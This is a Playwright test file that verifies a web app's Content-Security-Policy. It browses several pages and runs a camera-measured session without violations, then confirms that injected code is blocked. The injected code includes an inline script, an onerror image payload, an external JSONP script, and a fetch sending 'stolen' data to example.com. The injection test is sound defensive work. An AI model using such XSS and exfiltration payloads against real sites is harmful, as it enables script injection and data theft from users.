import { expect, test } from "@playwright/test";
import { addContent, apiLogin, fakeCamArgs } from "./helpers";

/* Content-Security-Policy: injected scripts don't run and can't send data out, while the site itself
   (model, camera, fonts, YouTube) breaks no rule. */
test.use({ launchOptions: { args: fakeCamArgs("face.y4m") } });

type W = Window & { __violations: string[]; __pwned?: number };

test("injected code is blocked; a full measured session has no violations", async ({ page, request }) => {
  const { token } = await apiLogin(page, request);
  const text = await addContent(request, token, { type: "text", title: "CSP", source: "טקסט. ".repeat(100) });
  const yt = await addContent(request, token, { type: "youtube", title: "YT", source: "https://www.youtube.com/watch?v=aqz-KE-bpKQ" });
  await page.addInitScript(() => {
    (window as unknown as W).__violations = [];
    document.addEventListener("securitypolicyviolation", (e) =>
      (window as unknown as W).__violations.push(`${e.effectiveDirective} ${e.blockedURI} ${e.sourceFile}`));
  });
  const violations = () => page.evaluate(() => (window as unknown as W).__violations);

  for (const path of ["/library", "/history", "/journal", "/profile", `/content/${yt}`]) {
    await page.goto(path);
    await page.waitForLoadState("load");
    await page.waitForTimeout(1500);
    expect(await violations(), path).toEqual([]);
  }

  await page.goto(`/content/${text}`);
  await page.getByRole("button", { name: "התחל סשן" }).click();
  await page.getByRole("button", { name: "אני מסכים" }).click();
  await expect(page.getByTestId("score")).toHaveText(/^(0\.\d\d|1\.00)$/, { timeout: 40_000 });
  expect(await violations()).toEqual([]);

  const attack = await page.evaluate(async () => {
    const w = window as unknown as W;
    const inline = document.createElement("script");
    inline.textContent = "window.__pwned = 1";
    document.body.append(inline);
    const holder = document.createElement("div");
    holder.innerHTML = '<img src="/nope" onerror="window.__pwned = 2">';
    document.body.append(holder);
    const external = document.createElement("script");
    external.src = "https://www.youtube.com/oembed?callback=alert"; // same host as the player, other path
    document.body.append(external);
    const leaked = await fetch("https://example.com/?stolen=1", { mode: "no-cors" }).then(() => true, () => false);
    await new Promise((r) => setTimeout(r, 1000));
    return { pwned: w.__pwned, leaked, directives: w.__violations.map((v) => v.split(" ")[0]).sort() };
  });
  expect(attack.pwned).toBeUndefined();
  expect(attack.leaked).toBe(false);
  expect(attack.directives).toEqual(["connect-src", "script-src-attr", "script-src-elem", "script-src-elem"]);
});
